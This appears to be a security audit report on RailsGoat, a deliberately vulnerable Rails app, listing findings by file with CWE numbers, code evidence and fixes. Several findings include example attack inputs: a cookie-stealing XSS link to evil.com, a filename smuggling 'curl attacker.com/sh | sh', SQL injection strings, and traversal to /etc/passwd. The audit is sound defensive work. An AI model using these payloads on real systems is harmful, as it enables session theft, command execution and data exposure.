
## Dockerfile

### [MEDIUM] Container runs as root user
- **File**: `Dockerfile:1-9`
- **CWE**: CWE-250 (Execution with Unnecessary Privileges)
- **Evidence**:
```
FROM --platform=linux/amd64 ruby:3.4.1
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
RUN mkdir /myapp
WORKDIR /myapp
ADD Gemfile /myapp/Gemfile
ADD Gemfile.lock /myapp/Gemfile.lock
RUN gem install bundler
RUN bundle install
ADD . /myapp
```
- **Explanation**: The Dockerfile never declares a `USER`, so the Rails application runs as `root` inside the container. If the application is compromised (e.g., via RCE or a vulnerable dependency in `bundle install`'sGemfile gems), the attacker gains root privileges in the container, facilitating container escape, tampering with mounted volumes, and lateral movement. Add a non-root user (e.g., `RUN useradd app && USER app`) and chown `/myapp`.

### [LOW] Unpinned build tool and dependency installation over network without integrity verification
- **File**: `Dockerfile:7`
- **CWE**: CWE-1357 (Reliance on Uncontrolled Component / unpinned dependency)
- **Evidence**:
```
RUN gem install bundler
```
- **Explanation**: Bundler is installed at the latest available version rather than a pinned version (e.g., `gem install bundler -v 2.5.4`). Combined with `bundle install` resolving against the Gemfile.lock, an unreviewed or compromised new bundler release could alter install behavior or execute malicious post-install hooks, undermining the reproducibility and supply-chain integrity the lockfile is meant to provide.

## app/controllers/admin_controller.rb

### [CRITICAL] Mass assignment allows privilege escalation to admin
- **File**: `app/controllers/admin_controller.rb:39-45`
- **CWE**: CWE-915
- **Evidence**:
```ruby
user_params = params[:user].to_unsafe_h if params[:user].respond_to?(:to_unsafe_h)
user_params ||= params[:user]

# Filter out password fields if blank to avoid validation errors
filtered_params = user_params.reject { |k, v| (k == "password" || k == "password_confirmation") && v.blank? }

user.update(filtered_params)
```
- **Explanation**: There is no use of strong parameters (`params.require(...).permit(...)`). Any authenticated user who can reach `update_user` can submit `user[admin]=true` (or any other attribute, e.g. `email`, password reset fields) and arbitrarily modify another user's attributes, including granting themselves or an account admin privileges. Full account takeover / privilege escalation.

### [HIGH] SQL injection via column names in analytics
- **File**: `app/controllers/admin_controller.rb:13,17`
- **CWE**: CWE-89
- **Evidence**:
```ruby
fields = custom_fields.join(",")
...
@analytics = Analytics.hits_by_ip(params[:ip], fields)
```
```ruby
def custom_fields
  params.require(:field).keys
end
```
- **Explanation**: `fields` is built directly from attacker-controlled parameter *keys* (`params[:field].keys`) and passed into `Analytics.hits_by_ip`, where it is interpolated into the SELECT clause of a SQL query (typical implementation: `Analytics.select("#{fields}").where(ip: ip)`). Since keys are fully attacker-controlled strings with no allowlist, an attacker can inject SQL such as `field[1=1) UNION SELECT password_hash FROM users--]=x` to extract or manipulate data. The `params[:ip]` value is also passed unsanitized into the same query and is a likely secondary injection vector.

### [HIGH] Broken authorization: admin actions reachable by non-admins
- **File**: `app/controllers/admin_controller.rb:3,75-77`
- **CWE**: CWE-862
- **Evidence**:
```ruby
before_action :administrative, if: :admin_param, except: [:get_user]
...
def admin_param
  params[:admin_id] != "1"
end
```
- **Explanation**: Two flaws: (1) `get_user` is explicitly excluded from the `administrative` authorization check, so any authenticated (or even unauthenticated, depending on the base controller) user can retrieve arbitrary user records, including admin flags, email addresses, and password-hint data (`@user` is rendered by the view). (2) The `admin_param` condition means the authorization check is *skipped* whenever `params[:admin_id] == "1"`, so any user can invoke admin actions (`update_user`, `delete_user`) simply by passing `admin_id=1`, letting them edit or delete the primary admin account. This chains directly with the mass-assignment issue: any user can update user #1 or themselves without any admin check.

## app/controllers/api/v1/mobile_controller.rb

### [HIGH] Authentication bypass on all mobile API endpoints
- **File**: `app/controllers/api/v1/mobile_controller.rb:3`
- **CWE**: CWE-288 (Authentication Bypass Using an Alternate Path)
- **Evidence**:
```
skip_before_action :authenticated
```
- **Explanation**: The controller skips the global `authenticated` check entirely, so every action in this API is accessible to unauthenticated users. Combined with the generic `show`/`index` actions (which return `model.find(params[:id])` and `model.all` for arbitrary models), an attacker can fetch any record without credentials. The `mobile_request?` before_action is not a security control — it merely checks the User-Agent header, which any attacker can set to `ios` or `android`.

### [HIGH] Unsafe constantization of user-controlled parameter (arbitrary class instantiation)
- **File**: `app/controllers/api/v1/mobile_controller.rb:10` (same at line 17)
- **CWE**: CWE-470 (Use of Externally-Controlled Input to Select Classes or Code)
- **Evidence**:
```
model = params[:class].classify.constantize
respond_with model.find(params[:id]).to_json
```
- **Explanation**: `params[:class]` is fully attacker-controlled and passed to `.constantize` without a whitelist. An attacker can target any class in the application (e.g. `User`, `AdminUser`, or non-ActiveRecord classes). Instantiating arbitrary classes can trigger undesired code paths, and combined with the missing authentication, `?class=User` leaks all user records (`model.all.to_json`) — a mass data-exposure / broken access control issue (CWE-284). Exploit: `GET /api/v1/mobile?class=User&index=1` with any User-Agent header.

### [MEDIUM] Sensitive model data serialized to JSON without access control
- **File**: `app/controllers/api/v1/mobile_controller.rb:11`
- **CWE**: CWE-200 (Exposure of Sensitive Information)
- **Evidence**:
```
respond_with model.find(params[:id]).to_json
```
- **Explanation**: `.to_json` on an arbitrary model serializes all attributes, potentially including password digests, tokens, and other sensitive columns, and there is no authorization check that the caller may read the record. Any attacker can enumerate IDs (IDOR) to dump records of other users.

## app/controllers/application_controller.rb

### [HIGH] CSRF protection disabled
- **File**: `app/controllers/application_controller.rb:9`
- **CWE**: CWE-352
- **Evidence**:
```
#protect_from_forgery with: :exception
```
- **Explanation**: `protect_from_forgery` is commented out, so no CSRF token verification is performed on any state-changing request. An attacker can forge cross-site requests (e.g., via an auto-submitting form on a malicious page) to perform actions as the authenticated victim — transfer funds, change account data, etc. The sarcastic comment about "sea-surfing" confirms this was deliberately disabled.

### [MEDIUM] Unsanitized CSS injection (XSS)
- **File**: `app/controllers/application_controller.rb:58-60`
- **CWE**: CWE-79
- **Evidence**:
```
def sanitize_font(css)
  css
end
```
- **Explanation**: The helper, exposed to views via `helper_method`, returns the input CSS unmodified despite its name. If views render user-supplied font/style values through this helper, an attacker can inject arbitrary CSS/HTML (e.g., `expression()`, `url()` exfiltration, `</style><script>`) leading to XSS or data exfiltration.

### [MEDIUM] Authentication via predictable auth token cookie
- **File**: `app/controllers/application_controller.rb:20`
- **CWE**: CWE-598 / CWE-307
- **Evidence**:
```
User.find_by(auth_token: cookies[:auth_token].to_s)
```
- **Explanation**: Authentication is based on a raw bearer token stored in a plain cookie. If the token is never regenerated on login/logout (a common flaw with this pattern), it is vulnerable to session fixation and replay: an attacker who learns the token (e.g., via XSS, since the cookie is evidently not marked HttpOnly in a Rails-defaulted setup, or via logs) gains permanent account access. Combined with the disabled CSRF protection, cookie-based auth tokens are directly attacker-controllable.

### [LOW] Overly broad bare rescue suppresses errors
- **File**: `app/controllers/application_controller.rb:47-48`
- **CWE**: CWE-703
- **Evidence**:
```
rescue
   redirect = true
end
```
- **Explanation**: The bare `rescue` swallows all exceptions (including `NoMethodError` from malformed associations), masking failures in the info-completeness access check and making the control unreliable — errors that could bypass the intended redirect logic go unnoticed.

## app/controllers/benefit_forms_controller.rb

### [CRITICAL] Unsafe constantization of user-controlled parameter (arbitrary class instantiation)
- **File**: `app/controllers/benefit_forms_controller.rb:12`
- **CWE**: CWE-470 (Unsafe Reflection)
- **Evidence**:
```ruby
file = params[:type].constantize.new(path)
```
- **Explanation**: An attacker fully controls `params[:type]`, so they can constantize any Ruby class in the application (e.g., `File`, `IO`, `Tempfile`, or any model) and call `.new(path)` with an attacker-controlled argument. Instantiating classes like `IO`/`File` can expose file handles to arbitrary paths, and with other classes can trigger side effects (network connections, command execution via classes whose constructors shell out, e.g. `Open3`-based or ZIP-handling classes). This is a remote-code-execution-primitive class of vulnerability.

### [HIGH] Path traversal in file download
- **File**: `app/controllers/benefit_forms_controller.rb:11-13`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory)
- **Evidence**:
```ruby
path = params[:name]
file = params[:type].constantize.new(path)
send_file file, disposition: "attachment"
```
- **Explanation**: `params[:name]` is used directly as the file path with no validation or restriction to the `public/data` directory. An attacker can request `?type=File&name=/etc/passwd` or `name=../../config/database.yml` (or `config/master.key`) to download arbitrary files from the server, including application secrets. There is also no authorization check tying the file to the `current_user`, so any authenticated (or unauthenticated, depending on route config) user can read any file.

### [MEDIUM] Download lacks authorization (broken access control)
- **File**: `app/controllers/benefit_forms_controller.rb:9-17`
- **CWE**: CWE-862 (Missing Authorization)
- **Evidence**:
```ruby
def download
 begin
   path = params[:name]
   ...
   send_file file, disposition: "attachment"
```
- **Explanation**: The `download` action never checks that the requested file belongs to `current_user`. Any user can enumerate and download other users' uploaded benefit documents (which contain sensitive PII/health/benefit data) simply by guessing or listing filenames exposed by `index` (`load_uploaded_files` lists all files in the shared directory, shown to every user).

## app/controllers/password_resets_controller.rb

### [CRITICAL] Insecure deserialization of user-controlled data via Marshal.load
- **File**: `app/controllers/password_resets_controller.rb:6`
- **CWE**: CWE-502
- **Evidence**:
```
user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?
```
- **Explanation**: The `:user` parameter is fully attacker-controlled and passed directly to `Marshal.load`, which can instantiate arbitrary Ruby objects. An attacker can craft a gadget-chain payload (e.g., via `ERB`, `Kernel#system`, or known RCE gadget chains in Rails/available gems) that executes arbitrary code when deserialized. Since `skip_before_action :authenticated` makes this endpoint reachable without login, this is unauthenticated Remote Code Execution — the most severe outcome possible.

### [HIGH] Weak, predictable password-reset token allows account takeover
- **File**: `app/controllers/password_resets_controller.rb:47-49`
- **CWE**: CWE-344 (and CWE-330)
- **Evidence**:
```
def generate_token(id, email)
  hash = Digest::MD5.hexdigest(email)
  "#{id}-#{hash}"
end
```
- **Explanation**: The reset token is just the user's ID plus the unsalted MD5 of their email address — both of which are guessable or publicly computable by anyone who knows (or enumerates) a victim's email. An attacker can compute the token for any known user, call `confirm_token` with it, and reset the victim's password without ever receiving the email, resulting in full account takeover. Tokens must be cryptographically random (e.g., `SecureRandom.hex(32)`), stored server-side, and single-use/expiring.

### [HIGH] Reflected XSS via `html_safe` on user-supplied input
- **File**: `app/controllers/password_resets_controller.rb:36`
- **CWE**: CWE-79
- **Evidence**:
```
flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: The `email` parameter is interpolated into the flash message and marked `html_safe`, bypassing Rails' output escaping. An attacker can send a victim a link such as `/forgot_password?email=<script>document.location='https://evil.com/?c='+document.cookie</script>`; when the error flash renders, the script executes in the victim's browser (session theft, phishing, CSRF bypass).

### [MEDIUM] Reset flow does not bind token validation to password change
- **File**: `app/controllers/password_resets_controller.rb:5-10`
- **CWE**: CWE-620
- **Evidence**:
```
user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?
...
user.password = params[:password]
user.save!
```
- **Explanation**: The `reset_password` action performs no server-side validation that a valid, non-expired reset token was presented for this user; the identity of the user being reset comes entirely from the client-supplied (and deserializable) `:user` parameter. Any client able to control that parameter (e.g., a forged POST) resets any account's password. Token verification state must be validated server-side (e.g., signed, expiring session/DB-backed token) before allowing the password change.

## app/controllers/pay_controller.rb

### [CRITICAL] Missing authorization on direct object reference — any Pay record can be destroyed
- **File**: `app/controllers/pay_controller.rb:28-35`
- **CWE**: CWE-639
- **Evidence**:
```
pay = Pay.find_by_id(params[:id])
if pay.present? and pay.destroy
```
- **Explanation**: The record is fetched only by ID with no check that it belongs to `current_user`. An attacker can delete any user's direct-deposit record by iterating IDs.

### [CRITICAL] Decryption oracle exposing bank account numbers
- **File**: `app/controllers/pay_controller.rb:38-42`
- **CWE**: CWE-200
- **Evidence**:
```
decrypted = Encryption.decrypt_sensitive_value(params[:value_to_decrypt])
... render json: {account_num: decrypted || "No Data" }
```
- **Explanation**: Any authenticated user can submit arbitrary ciphertext (e.g., another user's encrypted account number obtained from the `show` endpoint or DB) and receive the plaintext bank account number back. No ownership check and no rate limiting — a decryption oracle.

### [HIGH] Mass assignment / unvalidated input for bank data
- **File**: `app/controllers/pay_controller.rb:9-14`
- **CWE**: CWE-20
- **Evidence**:
```
pay = Pay.new(
  bank_account_num: params[:bank_account_num],
  bank_routing_num: params[:bank_routing_num],
  percent_of_deposit: params[:dd_percent],
  user_id: current_user.id
)
```
- **Explanation**: Raw params are stored without validation or authorization checks; attacker-controlled `dd_percent` (e.g., "100" or malformed values) can corrupt payroll routing. Sensitive plaintext bank account numbers also appear to be persisted (encryption apparently only applied on read).

### [LOW] Exceptions from `save!` leak and unvalidated flash of success
- **File**: `app/controllers/pay_controller.rb:16`
- **CWE**: CWE-755
- **Evidence**:
```
msg = true if pay.save!
```
- **Explanation**: `save!` raises on validation failure, producing a 500 error instead of a handled JSON response; minor availability/handling weakness.

## app/controllers/sessions_controller.rb

### [HIGH] Open Redirect via user-supplied `url` parameter
- **File**: `app/controllers/sessions_controller.rb:12,26`
- **CWE**: CWE-601
- **Evidence**:
```
path = params[:url].present? ? params[:url] : home_dashboard_index_path
...
redirect_to path
```
- **Explanation**: After a successful login, the application redirects the user to whatever value is supplied in the `url` parameter. An attacker can craft a phishing link such as `/login?url=https://evil.example.com` (absolute URLs are accepted by `redirect_to`). Victims who authenticate through the attacker's link are redirected to a malicious site, enabling credential-phishing campaigns that leverage the trusted application's login flow and facilitating OAuth/session-token leakage if tokens are ever passed via URL. The `new` action also passes this value (`@url = params[:url]`, line 7) to the login form, making it easy to render a hidden field that propagates the attacker-controlled destination. Validate that the URL is a relative, same-origin path (e.g., `path.start_with?("/") && !path.start_with?("//")` or use `url_for`/allowlist logic) before redirecting.

## app/controllers/tutorials_controller.rb

### [HIGH] ReDoS via catastrophic backtracking regex on user input
- **File**: `app/controllers/tutorials_controller.rb:23`
- **CWE**: CWE-1333
- **Evidence**:
```
email_pattern = /^([a-zA-Z0-9_\-\.]+)@((\[[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.)|(([a-zA-Z0-9\-]+\.)+))([a-zA-Z]{2,4}|[0-9]{1,3})(\]?)$/
...
is_valid = email =~ email_pattern
```
- **Explanation**: An attacker supplies a crafted `email` parameter causing catastrophic backtracking, hanging the worker. Rails 8's default `Regexp.timeout` (1s) limits it to CPU burn per request, but repeated requests amplify resource consumption into an effective DoS. The comment itself acknowledges this (lines 10–15). The `redos_username` endpoint (line 57, `/^(a+)+$/`) has the same issue with exponential backtracking.

### [HIGH] ReDoS via nested quantifiers regex on user input
- **File**: `app/controllers/tutorials_controller.rb:57`
- **CWE**: CWE-1333
- **Evidence**:
```
username_pattern = /^(a+)+$/
...
is_valid = username =~ username_pattern
```
- **Explanation**: Canonical nested-quantifier ReDoS. Input like `"a"*30 + "b"` triggers exponential backtracking, consuming CPU until `Regexp::TimeoutError`. Repeated requests exhaust server resources (denial of service).

### [MEDIUM] Unauthenticated endpoints missing authentication
- **File**: `app/controllers/tutorials_controller.rb:4`
- **CWE**: CWE-306
- **Evidence**:
```
skip_before_action :authenticated
```
- **Explanation**: All controller actions, including the vulnerable `redos_email`/`redos_username` endpoints, are reachable without authentication, letting unauthenticated attackers repeatedly trigger the ReDoS endpoints to exhaust server resources with no access barrier.

### [LOW] Verbose error response leaks exception details
- **File**: `app/controllers/tutorials_controller.rb:189`
- **CWE**: CWE-209
- **Evidence**:
```
rescue => e
  render json: { error: e.message }, status: :internal_server_error
```
- **Explanation**: Raw exception messages are returned to the client, potentially disclosing internal details (paths, gem versions, query errors) to aid further attacks.

## app/controllers/users_controller.rb

### [CRITICAL] SQL Injection in user lookup
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-89
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]
```
- **Explanation**: `params[:user][:id]` is interpolated directly into a SQL string. An attacker can submit e.g. `id = "1' OR id = (SELECT id FROM users LIMIT 1) --"` to select and then update arbitrary user records (see broken access control below), or use UNION/error-based payloads to extract data from the database (e.g. password hashes).

### [HIGH] Broken access control / IDOR in update (mass assignment of arbitrary user)
- **File**: `app/controllers/users_controller.rb:26-36`
- **CWE**: CWE-639
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]

if user
  user.update(user_params_without_password)
```
- **Explanation**: The `update` action never verifies that the target user is `current_user`. Any authenticated user can pass another user's `id` and modify that account's email, name, and password, effectively taking over other users' accounts.

### [HIGH] Privilege escalation via mass assignment of `admin`
- **File**: `app/controllers/users_controller.rb:55` (and `50`)
- **CWE**: CWE-915
- **Evidence**:
```ruby
params.require(:user).permit(:email, :admin, :first_name, :last_name)
```
(and `params.require(:user).permit!` in `user_params`, used by `create`)
- **Explanation**: The `:admin` attribute is whitelisted, so a regular user can send `user[admin]=true` in an update (or registration) request to escalate their own account to administrator. `permit!` in `user_params` additionally allows setting *any* attribute (e.g. `admin`, password hashes, etc.) at signup.

### [LOW] Unauthenticated password change flow not confirmed by current password
- **File**: `app/controllers/users_controller.rb:33-34`
- **CWE**: CWE-620
- **Evidence**:
```ruby
if params[:user][:password].present? && (params[:user][:password] == params[:user][:password_confirmation])
  user.password = params[:user][:password]
```
- **Explanation**: Password changes are accepted without requiring the user's current password. Combined with the IDOR above, a session-hijacked or CSRF'd request (or any authenticated attacker targeting another user) can silently reset a victim's password.

## app/controllers/work_info_controller.rb

### [HIGH] Insecure Direct Object Reference — user_id taken from request without authorization check
- **File**: `app/controllers/work_info_controller.rb:4`
- **CWE**: CWE-639
- **Evidence**:
```
@user = User.find_by(id: params[:user_id])
```
- **Explanation**: The controller looks up any user by an attacker-controlled `params[:user_id]` without verifying it matches the authenticated user (`current_user`) or that the caller is authorized to view that profile. Any logged-in user can pass arbitrary `user_id` values (e.g., enumerating IDs) to view other users' work information. The only restriction is that the target isn't an admin, which still leaves all non-admin users' data exposed — broken access control / IDOR.

## app/models/benefits.rb

### [HIGH] Path traversal via unvalidated upload filename
- **File**: `app/models/benefits.rb:6`
- **CWE**: CWE-22
- **Evidence**:
```
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
```
- **Explanation**: `file.original_filename` is client-controlled. A crafted filename such as `../../../config/initializers/evil.rb` or an absolute path like `/tmp/pwn` lets an attacker write arbitrary content to arbitrary locations on the server (e.g., overwriting application code, cron files, or config), leading to remote code execution. The filename must be sanitized (e.g., `File.basename`) and rewritten server-side.

### [HIGH] OS command injection in backup shell command
- **File**: `app/models/benefits.rb:15`
- **CWE**: CWE-78
- **Evidence**:
```
silence_streams(STDERR) { system("cp #{full_file_name} #{data_path}/bak#{Time.zone.now.to_i}_#{file.original_filename}") }
```
- **Explanation**: The filename (attacker-controlled via upload) is interpolated into a shell command executed with `system`. A filename like `x; curl attacker.com/sh | sh` yields arbitrary command execution as the application user. Use `FileUtils.cp` with a sanitized filename instead of shelling out.

### [MEDIUM] Files uploaded into publicly served directory
- **File**: `app/models/benefits.rb:5`
- **CWE**: CWE-552
- **Evidence**:
```
data_path = Rails.root.join("public", "data")
```
- **Explanation**: Uploaded files are written to `public/`, making them directly downloadable by anyone who knows or guesses the URL. This can expose confidential benefits data or serve attacker-controlled content (stored XSS / malware hosting) from the application's own origin. Store uploads outside `public/` and serve them through authenticated, authorized controller logic.

## app/models/user.rb

### [HIGH] Passwords hashed with unsalted MD5
- **File**: `app/models/user.rb:55`
- **CWE**: CWE-328
- **Evidence**:
```
self.password = Digest::MD5.hexdigest(self.password)
```
- **Explanation**: MD5 without a salt is cryptographically broken; attackers who obtain the password hash column (via SQLi, backup leak, etc.) can crack passwords rapidly with rainbow tables/GPU brute-force. Use bcrypt/argon2 with per-user salt.

### [HIGH] MD5-hashed password comparison in authenticate / timing-side-channel
- **File**: `app/models/user.rb:45`
- **CWE**: CWE-208
- **Evidence**:
```
if user.password == Digest::MD5.hexdigest(password)
```
- **Explanation**: Non-constant-time string comparison of credentials leaks timing information about the stored hash, aiding offline/timing attacks. Should use a secure password-hashing library with `secure_compare`.

### [MEDIUM] Authentication raises exceptions revealing account existence
- **File**: `app/models/user.rb:44`
- **CWE**: CWE-204
- **Evidence**:
```
raise "#{email} doesn't exist!" if !(user)
```
- **Explanation**: Distinct error message/behavior for nonexistent vs. wrong-password accounts lets attackers enumerate valid user emails.

### [MEDIUM] auth_token derived deterministically from user ID (predictable token)
- **File**: `app/models/user.rb:61`
- **CWE**: CWE-341
- **Evidence**:
```
self[column] = Encryption.encrypt_sensitive_value(self.id)
```
- **Explanation**: The authentication token is a deterministic encryption of the sequential user ID. If `Encryption` uses a static key/IV, tokens are predictable/guessable, allowing session or password-reset token forgery for other users. Use `SecureRandom` tokens instead.

## app/models/work_info.rb

### [HIGH] Hardcoded/static encryption key for sensitive data
- **File**: `app/models/work_info.rb:29-32`
- **CWE**: CWE-798
- **Evidence**:
```
def key
  raise "Key Missing" unless KEY.present?
  KEY
end
```
- **Explanation**: The encryption key for SSNs comes from a global constant `KEY` shared by all records rather than a per-user key or properly managed secret. Any user of the codebase, repository dump, or leak of this constant decrypts every SSN in the database. Additionally, since the key is shared application-wide, one decryption capability applies to all users' data.

### [HIGH] Unauthenticated encryption (AES-CBC without MAC) — padding oracle / ciphertext tampering
- **File**: `app/models/work_info.rb:21-27`
- **CWE**: CWE-327
- **Evidence**:
```
aes = OpenSSL::Cipher.new(cipher_type)
aes.decrypt
aes.key = key[0..31]
aes.iv = iv if iv != nil
aes.update(self.encrypted_ssn) + aes.final
```
- **Explanation**: SSNs are encrypted with AES-256-CBC but no HMAC/AEAD is applied. CBC ciphertext is malleable: an attacker with write access to `encrypted_ssn` (e.g., via parameter tampering or SQLi) can flip bits in the previous ciphertext block to alter decrypted plaintext, and padding-oracle-style differential behavior on `aes.final` (PaddingError vs. other exceptions) can leak plaintext. Should use authenticated encryption (e.g., AES-GCM or `encrypt_and_sign` via ActiveSupport MessageEncryptor).

### [MEDIUM] Decryption failure leaks no protection for invalid IV / nil handling inconsistency
- **File**: `app/models/work_info.rb:25`
- **CWE**: CWE-329
- **Evidence**:
```
aes.iv = iv if iv != nil
```
- **Explanation**: If the per-user IV is missing (`nil`), the cipher silently reuses the default/nil IV state instead of failing; combined with a fixed shared key, encrypting the same SSN with a nil IV yields deterministic ciphertext enabling equality correlation of SSNs across records. The `last_four` helper at line 9 also invokes decryption unconditionally, so any error path exposes raw crypto exceptions to users.

_No other vulnerabilities found._

## app/views/layouts/shared/_header.html.erb

### [HIGH] Reflected/Stored XSS via `html_safe` on user-controlled data
- **File**: `app/views/layouts/shared/_header.html.erb:47`
- **CWE**: CWE-79
- **Evidence**:
```
<span class="text-dark"><%= current_user.first_name.html_safe %></span>
```
- **Explanation**: The user's first name is rendered with `html_safe`, which bypasses Rails' automatic ERB escaping. If an attacker registers/updates an account with a `first_name` containing `<script>...</script>` or an `<img onerror=...>` payload, the raw HTML/JavaScript executes in the browser of any user (including admins) who views the header while that account is logged in. This enables session hijacking, credential theft, and defacement; since it executes in the victim's authenticated session context, it can also be leveraged for CSRF-style actions. Removing `.html_safe` restores auto-escaping and fixes the issue.

## app/views/sessions/new.html.erb

### [HIGH] Reflected XSS via location.hash written to DOM
- **File**: `app/views/sessions/new.html.erb:89`
- **CWE**: CWE-79
- **Evidence**:
```javascript
var paramValue = decodeURIComponent(hashParam.split('=')[1]);
// VULNERABLE: Directly writing user input to DOM
document.write("<div class='alert alert-info mt-3'>" + paramValue + "</div>");
```
- **Explanation**: The value of the URL fragment (`#key=value`) is decoded and concatenated directly into an HTML string passed to `document.write`. An attacker who lures a victim to `https://app/sessions/new#x=<img src=x onerror=alert(document.cookie)>` executes arbitrary JavaScript in the login page's origin (session theft, credential capture via injected fake login forms). The fragment is not sent to the server, so server-side protections/ CSP nonce handling of rendered content do not apply.

## config/initializers/constants.rb

### [HIGH] Hardcoded cryptographic secrets in source code
- **File**: `config/initializers/constants.rb`:2-4
- **CWE**: CWE-798
- **Evidence**:
```
ACCESS_TOKEN_SALT = "S4828341189aefiasd#ASDF"

RG_IV = "PPKLKAJDKGHALDJL482823458028"
```
- **Explanation**: A token salt and an encryption IV are hardcoded in the repository. Anyone with source access (or leaked repo) can forge access tokens and, knowing the IV, assist in decrypting or predicting ciphertexts generated with `RG_IV`. Secrets should be provided via environment variables or a secrets manager, and IVs must be randomly generated per encryption operation (a fixed IV defeats semantic security under CBC/CTR modes).

## config/initializers/key.rb

### [HIGH] Hardcoded secret key in source code
- **File**: `config/initializers/key.rb:16`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
  else
    KEY = "123456789101112123456789101112123456789101112"
  end
```
- **Explanation**: A cryptographic secret key is hardcoded in the source repository. Anyone with access to the codebase (or a leaked repository) obtains the key, which is used for cryptographic operations elsewhere in the application. Because the constant is defined only outside production, there is also a risk that the empty production branch leads to failures or that developers copy this pattern into other environments. The key should be stored in encrypted credentials (`credentials.yml.enc`) or environment variables, never committed in plaintext.

## config/initializers/session_store.rb

### [HIGH] Session cookie with httponly disabled
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-1004
- **Evidence**:
```
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: Explicitly setting `httponly: false` makes the Rails session cookie readable by client-side JavaScript. Any XSS vulnerability allows an attacker to steal the session cookie (via `document.cookie`) and hijack authenticated user sessions, defeating the built-in XSS-to-session-theft mitigation that HttpOnly normally provides. The cookie should be marked HttpOnly (and ideally `secure: true` in production).

## openshift-configs/Dockerfile

### [MEDIUM] Use of End-of-Life Ruby runtime in Docker image
- **File**: `openshift-configs/Dockerfile:1`
- **CWE**: CWE-1104 (Use of Unmaintained Third Party Components)
- **Evidence**:
```
FROM ruby:2.6.5
```
- **Explanation**: Ruby 2.6.5 reached end-of-life in March 2022 and no longer receives security patches. All known CVEs in the Ruby interpreter, its standard library, and bundled components (e.g., CVE-2021-41817 date parsing ReDoS, HTTP request smuggling issues in WEBrick/Net::Protocol) remain unpatched in this image. Any application built from this Dockerfile inherits these unremediated interpreter-level vulnerabilities. Upgrading to a supported Ruby release (e.g., 3.2.x/3.3.x) is required to receive interpreter security fixes.
